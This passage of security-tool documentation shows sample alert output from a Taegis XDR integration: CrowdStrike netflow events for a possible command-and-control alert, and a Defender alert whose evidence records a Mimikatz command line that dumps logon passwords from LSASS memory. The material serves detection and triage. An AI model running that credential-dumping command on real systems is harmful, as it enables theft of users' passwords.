'tenant_id': '96072', 'user': {'name': 'amanda.walters', 'original_name': 'amanda.walters'}, 'username': 'amanda.walters', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:2b43002a-a1ba-5450-a27f-fe2bd775aed4', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:2463.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1774135762000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473134934', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:2b43002a-a1ba-5450-a27f-fe2bd775aed4', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 2463, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:37eb1cd7-d536-51ee-8fec-2c78696a2e77', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:7141.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1774222141000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473134953', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:37eb1cd7-d536-51ee-8fec-2c78696a2e77', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 7141, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:e09cac25-e82f-5ecd-bafb-76fc60534eee', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:41438.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1781195803000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473135012', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:e09cac25-e82f-5ecd-bafb-76fc60534eee', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 41438, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:d676d89d-eeec-5ac8-8508-f343d032a61b', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:53325.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1781541411000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473135105', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:d676d89d-eeec-5ac8-8508-f343d032a61b', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 53325, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:61924eac-5760-5675-ae2c-861504867c35', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:62481.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1774049367000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473134890', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:61924eac-5760-5675-ae2c-861504867c35', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 62481, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:1c4ba437-38c3-5890-8df3-41bbfc055824', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:11780.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1774308578000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473134969', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:1c4ba437-38c3-5890-8df3-41bbfc055824', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 11780, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:d053ada3-f6b1-58ec-a9ae-f03035137fcd', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:16336.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1774394984000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473134989', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:d053ada3-f6b1-58ec-a9ae-f03035137fcd', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 16336, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:b11eddbd-0c24-5a0e-9a08-dd6c89cf894a', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:44420.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1781282238000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473135036', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:b11eddbd-0c24-5a0e-9a08-dd6c89cf894a', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 44420, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:0c0ef293-f706-585c-954d-7a2d0ea52499', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:47454.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1781368625000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473135059', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:0c0ef293-f706-585c-954d-7a2d0ea52499', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 47454, 'tenant_id': '96072', 'visibility': 'PRIVATE'}},<br/>{'id': 'event://priv:scwx.netflow:96072:1797377473000:4f5f8e63-6882-5585-b59e-fb00e5e3d336', 'event_data': {'alerts_resource_id': ['alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688'], 'destination_address': '203.0.113.1', 'destination_port': 443, 'enrichSummary': 'Netflow 172.16.23.10:50431.0 - 203.0.113.1:443.0 TCP', 'event_time_fidelity': 'SECOND', 'event_time_usec': '1781455028000000', 'host_id': 'b54eb552a87346a79f2721f8e1278221', 'ingest_time_usec': '1797377473135080', 'normalizer': 'crowdstrike-normalizer', 'processCorrelationID': {'pid': '1214134645947', 'timewindow': '0'}, 'protocol': 6, 'resource_id': 'event://priv:scwx.netflow:96072:1797377473000:4f5f8e63-6882-5585-b59e-fb00e5e3d336', 'sensor_cpe': 'cpe:2.3:a:crowdstrike:falcon:*:*:*:*:*:*:*:*', 'sensor_id': 'b54eb552a87346a79f2721f8e1278221', 'sensor_tenant': '00000000000000000000000000000004', 'sensor_type': 'ENDPOINT_CROWD_STRIKE', 'source_address': '172.16.23.10', 'source_port': 50431, 'tenant_id': '96072', 'visibility': 'PRIVATE'}} | alert://priv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688 | engine: {"name": "app:event-filter"}<br/>creator: {"detector": {"version": "v0.1.38", "detector_id": "app:event-filter:crowdstrike"}, "rule": {"rule_id": "6361b51a-133b-4e23-9912-93bc47535d00", "version": "sha1=07b2c8824c9a6189646b7df13b0a553dc0acc63f-1793746323"}}<br/>title: A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.<br/>description: A process attempted to communicate using a standard application layer protocol, possibly to a command and control server. Adversaries can use this to blend in with normal network traffic and evade detection. Review the process tree.<br/>confidence: 0.5<br/>severity: 0.6<br/>created_at: {"seconds": 1797377476} | ENDPOINT_CROWD_STRIKE | OPEN | false | 96072 | [https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688](https:<span>//</span>ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:crowdstrike:96072:1797377476058:965cfdb3-b1ae-5e4f-b7eb-c194d3cae688) |

#### Command example

```!taegis-fetch-alerts ids="alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8"```

#### Context Example

```json
{
    "TaegisXDR": {
        "Alerts": {
            "attack_technique_ids": [
                "T1003",
                "T1550.002"
            ],
            "entities": {
                "entities": [
                    "computerName:sro-ki04.sci.local",
                    "fileMd5:f4e36ed080e6ea1e4537a4d09bd54b64",
                    "fileName:mimikatz.exe",
                    "fileName:powershell.exe",
                    "fileSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                    "fileSha256:81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b",
                    "hostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                    "hostName:sro-ki04.sci.local",
                    "hostNameAndHostId:sro-ki04.sci.local:75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                    "hostNameAndHostIpAddress:sro-ki04.sci.local:172.16.23.15",
                    "hostNameAndHostIpAddress:sro-ki04.sci.local:fe80::5a37:5a85:cc06:74b4",
                    "programMd5:f4e36ed080e6ea1e4537a4d09bd54b64",
                    "programSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                    "programSha256:81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b",
                    "sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                    "sensorId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                    "sensorType:ENDPOINT_MICROSOFT_ATP",
                    "userName:sci\\tom.wall"
                ],
                "relationships": [
                    {
                        "from_entity": "computerName:sro-ki04.sci.local",
                        "relationship": "isAlso",
                        "to_entity": "sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478"
                    },
                    {
                        "from_entity": "fileName:mimikatz.exe",
                        "relationship": "executedOn",
                        "to_entity": "sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478"
                    },
                    {
                        "from_entity": "fileName:powershell.exe",
                        "relationship": "executes",
                        "to_entity": "fileName:mimikatz.exe"
                    },
                    {
                        "from_entity": "fileSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                        "relationship": "isAlso",
                        "to_entity": "fileName:mimikatz.exe"
                    },
                    {
                        "from_entity": "fileSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                        "relationship": "executedOn",
                        "to_entity": "sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478"
                    },
                    {
                        "from_entity": "hostName:sro-ki04.sci.local",
                        "relationship": "is",
                        "to_entity": "ipAddress:172.16.23.15"
                    },
                    {
                        "from_entity": "hostName:sro-ki04.sci.local",
                        "relationship": "is",
                        "to_entity": "ipAddress:fe80::5a37:5a85:cc06:74b4"
                    },
                    {
                        "from_entity": "hostName:sro-ki04.sci.local",
                        "relationship": "is",
                        "to_entity": "sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478"
                    },
                    {
                        "from_entity": "userName:sci\\tom.wall",
                        "relationship": "executes",
                        "to_entity": "fileSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad"
                    }
                ]
            },
            "event_ids": [
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:microsoft-atp-normalizer:96072:1769430998895:4f7823a9-2b48-5747-89a5-d5985a7d94e3",
                            "alert://priv:microsoft-atp-normalizer:96072:1769776729673:a3b6d600-96a5-59f1-935c-0054c48e1c31",
                            "alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8",
                            "alert://priv:event-filter:96072:1769776741055:90924b2c-2bd2-5ebe-962b-b27bfa4ea930",
                            "alert://priv:event-filter:96072:1769776741055:5694a1b2-7314-5445-8a26-fef872f34295",
                            "alert://priv:event-filter:96072:1769776741055:cc09cb59-9821-556c-8415-93c01ded7db4",
                            "alert://priv:event-filter:96072:1769776741055:0f3f9453-e683-5fce-bc97-2ea947701417",
                            "alert://priv:microsoft-atp-normalizer:96072:1769776881242:983d730d-d44d-5ef3-8cf2-7d393d75d4f7",
                            "alert://priv:microsoft-atp-normalizer:96072:1769431283261:522d19c2-d559-5717-903a-099ceee9063b"
                        ],
                        "commandline": "\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit",
                        "computer": {
                            "domain": "sci.local",
                            "name": "sro-ki04",
                            "original_name": "sro-ki04"
                        },
                        "computer_name": "sro-ki04",
                        "enrichSummary": "\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit",
                        "event_time_fidelity": "MICRO",
                        "event_time_usec": "1769776437500775",
                        "host_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                        "host_program": {
                            "access_time_usec": "1727682569786547",
                            "basename": "mimikatz.exe",
                            "create_time_usec": "1727682569786547",
                            "file_hash": {
                                "md5": "f4e36ed080e6ea1e4537a4d09bd54b64",
                                "sha1": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                                "sha256": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                            },
                            "mod_time_us": "1727682569786547",
                            "path": "C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe",
                            "size": "1350048"
                        },
                        "image_path": "C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe",
                        "ingest": {
                            "availability_time_usec": "1769776739980395",
                            "normalizer_source": "INTERNAL",
                            "product": {
                                "category": [
                                    "ENDPOINT"
                                ],
                                "name": "DEFENDER",
                                "vendor": "MICROSOFT"
                            },
                            "transport": "AZURE_EVENT_HUB"
                        },
                        "ingest_time_usec": "1769776820467315",
                        "name": "mimikatz.exe",
                        "normalizer": "microsoft-atp-normalizer",
                        "original_data": "{\"time\":\"2026-01-30T12:39:14.1298556Z\",\"tenantId\":\"00000000-0000-0000-0000-000000000001\",\"operationName\":\"Publish\",\"category\":\"AdvancedHunting-AlertEvidence\",\"_TimeReceivedBySvc\":\"2026-01-30T12:39:14.0870000Z\",\"properties\":{\"Timestamp\":\"2026-01-30T12:36:31.61912Z\",\"AlertId\":\"da9adcd083-39f9-42be-a532-57bb9e4266f3_1\",\"EntityType\":\"Process\",\"EvidenceRole\":\"Related\",\"SHA1\":\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\",\"SHA256\":\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\",\"RemoteIP\":null,\"LocalIP\":null,\"RemoteUrl\":null,\"AccountName\":null,\"AccountDomain\":null,\"AccountSid\":null,\"AccountObjectId\":null,\"DeviceId\":null,\"ThreatFamily\":null,\"EvidenceDirection\":null,\"AdditionalFields\":\"{\\\"ProcessId\\\":\\\"5076\\\",\\\"CommandLine\\\":\\\"\\\\\\\"mimikatz.exe\\\\\\\" privilege::debug sekurlsa::logonpasswords exit\\\",\\\"ElevationToken\\\":\\\"Default\\\",\\\"CreationTimeUtc\\\":\\\"2026-01-30T12:33:57.5007753Z\\\",\\\"ImageFile\\\":{\\\"$id\\\":\\\"2\\\",\\\"Directory\\\":\\\"C:\\\\\\\\Users\\\\\\\\tom.wall\\\\\\\\Documents\\\\\\\\mim\\\\\\\\mimi\\\",\\\"Name\\\":\\\"mimikatz.exe\\\",\\\"Host\\\":{\\\"$id\\\":\\\"3\\\",\\\"DnsDomain\\\":\\\"sci.local\\\",\\\"HostName\\\":\\\"sro-ki04\\\",\\\"NetBiosName\\\":\\\"sro-ki04.sci.local\\\",\\\"OSFamily\\\":\\\"Windows\\\",\\\"OSVersion\\\":\\\"10.0\\\",\\\"IsDomainJoined\\\":true,\\\"IpInterfaces\\\":[{\\\"$id\\\":\\\"4\\\",\\\"Address\\\":\\\"172.16.23.15\\\",\\\"Type\\\":\\\"ip\\\"},{\\\"$id\\\":\\\"5\\\",\\\"Address\\\":\\\"fe80::5a37:5a85:cc06:74b4\\\",\\\"Type\\\":\\\"ip\\\"},{\\\"$id\\\":\\\"6\\\",\\\"Address\\\":\\\"127.0.0.1\\\",\\\"Type\\\":\\\"ip\\\"},{\\\"$id\\\":\\\"7\\\",\\\"Address\\\":\\\"::1\\\",\\\"Type\\\":\\\"ip\\\"}],\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-01-30T12:39:12.5204348Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Suspicious\\\",\\\"AnalysisDate\\\":\\\"2026-01-30T12:39:12.5204348Z\\\"}],\\\"LastVerdict\\\":\\\"Suspicious\\\",\\\"Asset\\\":true,\\\"DetailedRoles\\\":[\\\"PrimaryDevice\\\"],\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"host\\\",\\\"LeadingHost\\\":true,\\\"Role\\\":0,\\\"MachineId\\\":\\\"75d59114a4a74bff1faf9fb0f66aae97b7ff0478\\\",\\\"MachineIdType\\\":3,\\\"HostMachineId\\\":null,\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"EnrichmentType\\\":\\\"MachineIpInterfacesEnrichment\\\",\\\"IsIoc\\\":false,\\\"MergeByKey\\\":\\\"xp8MwzuFesfpmQ1HPVhlEk9tgH8=\\\",\\\"MergeByKeyHex\\\":\\\"C69F0CC33B857AC7E9990D473D5865124F6D807F\\\"},\\\"SizeInBytes\\\":1350048,\\\"FileHashes\\\":[{\\\"$id\\\":\\\"8\\\",\\\"Algorithm\\\":\\\"SHA1\\\",\\\"Value\\\":\\\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"9\\\",\\\"Algorithm\\\":\\\"MD5\\\",\\\"Value\\\":\\\"f4e36ed080e6ea1e4537a4d09bd54b64\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"10\\\",\\\"Algorithm\\\":\\\"SHA256\\\",\\\"Value\\\":\\\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\\\",\\\"Type\\\":\\\"filehash\\\"}],\\\"CreatedTimeUtc\\\":\\\"2024-09-30T07:49:29.7865476Z\\\",\\\"Type\\\":\\\"file\\\",\\\"LsHash\\\":\\\"efdff97f5f5d55f6bfdea657db9ad957eeda67fd69a975ed6e6ebbfefda7575d957f9a66b9fa9aa6b569aaaae97eee95695d6fb67effeff6765f5bd5a6dbaba7\\\",\\\"IsPe\\\":true,\\\"LastAccessTimeUtc\\\":\\\"2024-09-30T07:49:29.7865476Z\\\",\\\"LastWriteTimeUtc\\\":\\\"2024-09-30T07:49:29.7865476Z\\\",\\\"Publisher\\\":\\\"gentilkiwi (Benjamin DELPY)\\\",\\\"KnownPrevalence\\\":2,\\\"FirstSeen\\\":\\\"2024-10-12T08:34:55.5252361\\\"},\\\"Account\\\":{\\\"$id\\\":\\\"11\\\",\\\"InventoryIdentityId\\\":\\\"User_00000000-0000-0000-0000-000000000001_00000000-0000-0000-0000-000000000003\\\",\\\"Name\\\":\\\"tom.wall\\\",\\\"NTDomain\\\":\\\"SCI\\\",\\\"UPNSuffix\\\":\\\"smithscogwheels.com\\\",\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"Sid\\\":\\\"S-1-5-21-46304808-4088984431-2626083411-4998\\\",\\\"AadUserId\\\":\\\"00000000-0000-0000-0000-000000000002\\\",\\\"IsDomainJoined\\\":true,\\\"DisplayName\\\":\\\"Tom Wall\\\",\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-01-30T12:39:12.5204348Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Suspicious\\\",\\\"AnalysisDate\\\":\\\"2026-01-30T12:39:12.5204348Z\\\"}],\\\"LastVerdict\\\":\\\"Suspicious\\\",\\\"Asset\\\":true,\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"account\\\",\\\"UserPrincipalName\\\":\\\"user4@example.com\\\",\\\"Role\\\":0,\\\"ReferenceId\\\":\\\"61df3053-6f47-47d4-b376-75e2038e6bcd:362e1e26b3fc\\\",\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"IsIoc\\\":true,\\\"MergeByKey\\\":\\\"8QrcYFpmqKqUo7xC/CbNsN3O0Sc=\\\",\\\"MergeByKeyHex\\\":\\\"F10ADC605A66A8AA94A3BC42FC26CDB0DDCED127\\\"},\\\"ParentProcess\\\":{\\\"$id\\\":\\\"12\\\",\\\"ProcessId\\\":\\\"3648\\\",\\\"CreationTimeUtc\\\":\\\"2026-01-30T12:33:56.4412515Z\\\",\\\"ImageFile\\\":{\\\"$id\\\":\\\"13\\\",\\\"Directory\\\":\\\"\\\\\\\\Device\\\\\\\\HarddiskVolume1\\\\\\\\Windows\\\\\\\\System32\\\\\\\\WindowsPowerShell\\\\\\\\v1.0\\\",\\\"Name\\\":\\\"powershell.exe\\\",\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"Type\\\":\\\"file\\\"},\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"CreatedTimeUtc\\\":\\\"2026-01-30T12:33:56.4412515Z\\\",\\\"Type\\\":\\\"process\\\"},\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"CreatedTimeUtc\\\":\\\"2026-01-30T12:33:57.5007753Z\\\",\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-01-30T12:39:12.5204348Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Suspicious\\\",\\\"AnalysisDate\\\":\\\"2026-01-30T12:39:12.5204348Z\\\"}],\\\"LastVerdict\\\":\\\"Suspicious\\\",\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"process\\\",\\\"ReferenceId\\\":\\\"61df3053-6f47-47d4-b376-75e2038e6bcd:3e0da2d6b2da\\\",\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"IsIoc\\\":true,\\\"Role\\\":1,\\\"MergeByKey\\\":\\\"7TFsDS/2CCPDmr5olLWKSEI9XiU=\\\",\\\"MergeByKeyHex\\\":\\\"ED316C0D2FF60823C39ABE6894B58A48423D5E25\\\"}\",\"MachineGroup\":null,\"NetworkMessageId\":null,\"ServiceSource\":\"Microsoft Defender for Endpoint\",\"FileName\":\"mimikatz.exe\",\"FolderPath\":\"C:\\\\Users\\\\tom.wall\\\\Documents\\\\mim\\\\mimi\",\"ProcessCommandLine\":\"\\\"mimikatz.exe\\\" privilege::debug sekurlsa::logonpasswords exit\",\"EmailSubject\":null,\"ApplicationId\":null,\"Application\":null,\"DeviceName\":null,\"FileSize\":1350048,\"RegistryKey\":null,\"RegistryValueName\":null,\"RegistryValueData\":null,\"AccountUpn\":null,\"OAuthApplicationId\":null,\"Categories\":\"[\\\"CredentialAccess\\\"]\",\"Title\":\"Suspicious access to LSASS memory\",\"AttackTechniques\":\"[\\\"OS Credential Dumping (T1003)\\\",\\\"LSASS Memory 